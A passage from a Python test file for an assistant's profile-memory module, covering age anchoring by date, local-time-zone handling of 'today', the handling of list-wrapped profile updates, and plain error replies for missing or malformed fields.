    pm.update("relationships", "son_age", "9", as_of="2020-12-27T12:00:00.000000Z")
    data = pm.load()
    assert "born ~1979" in str(data["root"]["age"]) and "born ~2011" in str(data["relationships"]["son_age"])
    pm.add_only("relationships", "daughter_age", "4", as_of="2020-06-01T12:00:00.000000Z")
    assert "born ~2015-12" in str(pm.load()["relationships"]["daughter_age"])
    pm.add_only("relationships", "nephew", "4 years old", as_of="2020-06-01T12:00:00.000000Z")
    assert "born ~2015-12" in str(pm.load()["relationships"]["nephew"])
    pm.update("relationships", "niece_age", "3")                                 # no date given: today
    assert T.anchor("3 years old").split("born ")[1][:6] in str(pm.load()["relationships"]["niece_age"])


# ════════════════════════════════════════════════════════════════════════════
# P10 — "today" is the owner's day
# ════════════════════════════════════════════════════════════════════════════
def test_today_is_the_local_date_near_midnight(monkeypatch):
    """World where it fails: at 01:30 on the owner's birthday (UTC+2) the UTC date is still yesterday, and
    the profile shows them a year younger until 02:00."""
    import os
    monkeypatch.setenv("TZ", "Asia/Tokyo")
    time.tzset()
    try:
        local = datetime.datetime.now().date()
        assert T._today() == local
        utc = datetime.datetime.now(datetime.timezone.utc).date()
        hour_utc = datetime.datetime.now(datetime.timezone.utc).hour
        assert (T._today() != utc) is (hour_utc >= 15)          # Tokyo is a day ahead for nine hours of each UTC day
    finally:
        monkeypatch.delenv("TZ")
        time.tzset()
    assert os.environ.get("TZ") != "Asia/Tokyo"


def test_the_local_date_differs_from_utc_on_the_far_side_of_the_world(monkeypatch):
    """World where it fails: `_today` reads the UTC date; in one of two opposite time zones the local date is
    another day at any moment, and there `_today` gives the wrong one."""
    seen = set()
    for tz in ("Pacific/Kiritimati", "Pacific/Pago_Pago"):                  # UTC+14 and UTC-11
        monkeypatch.setenv("TZ", tz)
        time.tzset()
        try:
            assert T._today() == datetime.datetime.now().date()
            seen.add(T._today())
        finally:
            monkeypatch.delenv("TZ")
            time.tzset()
    assert len(seen) == 2


# ════════════════════════════════════════════════════════════════════════════
# P12 — four small ones
# ════════════════════════════════════════════════════════════════════════════
def test_a_one_item_list_of_updates_is_that_update(tmp_path):
    """World where it fails: the model wraps its one update in a list and the field is dropped without a line."""
    reply = R("", "relationships", "wife", "Danae")
    reply["profile_update"] = [reply["profile_update"]]
    a = _agent(tmp_path, reply)
    _run(a, "USER: My wife is Danae.")
    assert _prof(a)["relationships"]["wife"] == "Danae"


def test_a_list_of_several_updates_is_logged_not_silently_dropped(tmp_path, log):
    """World where it fails: two updates in a list write nothing and the log says nothing, so the loss cannot
    be found."""
    reply = R("", "relationships", "wife", "Danae")
    reply["profile_update"] = [reply["profile_update"], {"category": "root", "key": "location", "value": "Kos"}]
    a = _agent(tmp_path, reply)
    _run(a, "USER: My wife is Danae and I live in Kos.")
    assert any(line.startswith("Profile Skip") and "list of 2" in line for line in log)


@pytest.mark.parametrize("rid,shown", [("sched-nightly", False), ("sub-7", False), ("job-3", False),
                                       ("probe-abc", False), ("req-owner-1", True)])
def test_only_the_owners_own_request_uses_up_a_matters_question(rid, shown):
    """World where it fails: a scheduled task reads the overview, every matter is marked "shown", and the
    owner's next "how are you" is told it already asked about the cousin."""
    now = time.time()
    ms = _ms(("The user's cousin is in the clinic.", "a", now - 3600, {}))
    token = request_id_context.set(rid)
    try:
        out = I._overview_matters(SimpleNamespace(memory_system=ms, profile_memory=None))
    finally:
        request_id_context.reset(token)
    assert ("clinic" in out) is shown
    (matter,) = M.open_matters(ms, now)
    assert (matter["shown"] > matter["stored"]) is shown


def test_a_category_that_holds_a_plain_value_is_not_overwritten_by_a_field(tmp_path):
    """World where it fails: `notes = "call Markos"` is replaced by `{"x": 1}` (or the write crashes) when a
    field is written under it."""
    pm = ProfileMemory(tmp_path)
    data = pm.load()
    data["oddcat"] = "a plain value"
    pm.save(data)
    out = pm.update("oddcat", "x", "1")
    assert str(out).startswith("Error") and pm.load()["oddcat"] == "a plain value"


def test_removing_from_a_field_that_is_not_there_answers_plainly(tmp_path):
    """World where it fails: remove_item raises KeyError and the tool reports a crash."""
    pm = ProfileMemory(tmp_path)
    pm.update("interests", "hobbies", "chess")
    assert "No item" in str(pm.remove_item("interests", "sports", "None"))      # the text a missing value prints as
    assert "No item" in str(pm.remove_item("no_such_category", "sports", "None"))
    assert pm.load()["interests"]["hobbies"] in ("chess", ["chess"])
